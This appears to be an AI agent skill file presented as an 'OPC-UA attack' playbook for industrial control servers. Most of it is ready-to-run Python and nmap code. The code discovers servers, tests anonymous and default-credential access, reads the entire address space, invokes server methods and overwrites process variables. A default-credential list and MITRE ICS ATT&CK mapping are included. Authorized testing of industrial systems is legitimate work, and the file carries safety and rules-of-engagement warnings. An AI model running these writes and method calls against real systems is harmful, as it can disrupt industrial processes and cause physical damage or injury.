---
name: ics-opcua
description: "OPC-UA attack skill — server discovery, authentication bypass, anonymous access, node browsing, method invocation, subscription abuse, certificate manipulation."
metadata:
  subdomain: ics-ot
  tags: [opcua, opc-ua, opc, ics, ot, scada, port-4840]
  mitre_ics_attack: [T0801, T0802, T0855, T0836, T0843, T0861, T0862]
---

# OPC-UA Attack

OPC Unified Architecture (OPC-UA) is the modern successor to classic OPC (COM/DCOM-based). It's platform-independent, supports encryption and authentication, but is frequently misconfigured with anonymous access enabled, self-signed certificates auto-accepted, or security mode set to None.

> **Safety Warning:** OPC-UA servers may directly control industrial processes. Method calls and variable writes can cause physical effects. Confirm RoE explicitly.

## Common Ports
- **4840/tcp** — OPC-UA default (binary protocol)
- **4843/tcp** — OPC-UA HTTPS transport
- **48010/tcp** — OPC-UA Discovery Server
- Vendor-specific ports vary widely

## Discovery & Enumeration

```bash
# Nmap OPC-UA discovery
nmap -p 4840,4843,48010 --open -sV 10.0.0.0/24

# OPC-UA specific NSE script (if available)
nmap -p 4840 --script opcua-info 10.0.0.0/24

# Python discovery using asyncua
python3 -I -c '
import asyncio
from asyncua import Client

async def discover():
    client = Client("opc.tcp://TARGET_IP:4840")
    servers = await client.connect_and_find_servers()
    for s in servers:
        print(f"Server: {s.ApplicationName.Text}")
        print(f"  URI: {s.ApplicationUri}")
        print(f"  Product: {s.ProductUri}")
        for url in s.DiscoveryUrls:
            print(f"  Discovery URL: {url}")
    
    endpoints = await client.connect_and_get_server_endpoints()
    for ep in endpoints:
        print(f"\nEndpoint: {ep.EndpointUrl}")
        print(f"  Security Mode: {ep.SecurityMode}")
        print(f"  Security Policy: {ep.SecurityPolicyUri}")
        print(f"  User Identity: {[t.TokenType for t in ep.UserIdentityTokens]}")
        
asyncio.run(discover())
'
```

## Authentication Testing

```python
# Test anonymous access
python3 -I -c '
import asyncio
from asyncua import Client

async def test_anon():
    client = Client("opc.tcp://TARGET_IP:4840")
    client.set_security_string("None,None,None")
    try:
        await client.connect()
        print("[+] Anonymous access ALLOWED — no authentication required")
        root = client.get_root_node()
        objects = await root.get_children()
        print(f"[+] Root has {len(objects)} child nodes")
        await client.disconnect()
    except Exception as e:
        print(f"[-] Anonymous access denied: {e}")
        
asyncio.run(test_anon())
'

# Test default credentials
# Common OPC-UA default credentials:
# admin/admin, admin/password, admin/1234, opcuser/opcuser
# guest/guest, Anonymous (no password)
```

## Node Browsing & Data Collection

```python
# Browse entire OPC-UA address space
python3 -I -c '
import asyncio
from asyncua import Client, ua

async def browse_all():
    client = Client("opc.tcp://TARGET_IP:4840")
    await client.connect()
    
    async def browse_recursive(node, depth=0):
        if depth > 5: return
        name = await node.read_browse_name()
        node_class = await node.read_node_class()
        prefix = "  " * depth
        
        if node_class == ua.NodeClass.Variable:
            try:
                val = await node.read_value()
                dtype = await node.read_data_type_as_variant_type()
                print(f"{prefix}[VAR] {name.Name} = {val} ({dtype})")
            except:
                print(f"{prefix}[VAR] {name.Name} (unreadable)")
        else:
            print(f"{prefix}[{node_class.name}] {name.Name}")
        
        children = await node.get_children()
        for child in children:
            await browse_recursive(child, depth + 1)
    
    root = client.get_root_node()
    await browse_recursive(root)
    await client.disconnect()

asyncio.run(browse_all())
'
```

## Method Invocation (HIGH RISK)

```python
# Call methods on OPC-UA server
python3 -I -c '
import asyncio
from asyncua import Client, ua

async def call_method():
    client = Client("opc.tcp://TARGET_IP:4840")
    await client.connect()
    
    # Find callable methods
    objects = client.get_objects_node()
    methods = await objects.get_methods()
    for m in methods:
        name = await m.read_browse_name()
        print(f"[METHOD] {name.Name} — NodeId: {m.nodeid}")
    
    # Example: Call a method (adjust NodeId to target)
    # result = await objects.call_method("2:MethodName", arg1, arg2)
    
    await client.disconnect()

asyncio.run(call_method())
'
```

## Variable Write (HIGH RISK — RoE Required)

```python
# Write to OPC-UA variable
python3 -I -c '
import asyncio
from asyncua import Client, ua

async def write_var():
    client = Client("opc.tcp://TARGET_IP:4840")
    await client.connect()
    
    node = client.get_node("ns=2;s=TargetVariable")
    original = await node.read_value()
    print(f"Original: {original}")
    
    # Write new value
    dv = ua.DataValue(ua.Variant(42.0, ua.VariantType.Double))
    await node.write_value(dv)
    
    # Verify
    new_val = await node.read_value()
    print(f"Written: {new_val}")
    
    # RESTORE
    dv = ua.DataValue(ua.Variant(original, ua.VariantType.Double))
    await node.write_value(dv)
    print(f"Restored: {original}")
    
    await client.disconnect()

asyncio.run(write_var())
'
```

## MITRE ICS ATT&CK Mapping
- **T0801** — Monitor Process State (node browsing, variable read)
- **T0802** — Automated Collection (subscription monitoring)
- **T0855** — Unauthorized Command Message (method call)
- **T0836** — Modify Parameter (variable write)
- **T0843** — Program Download (firmware/config upload via method)
- **T0861** — Point & Tag Identification (address space browsing)
- **T0862** — Supply Chain Compromise (certificate manipulation)
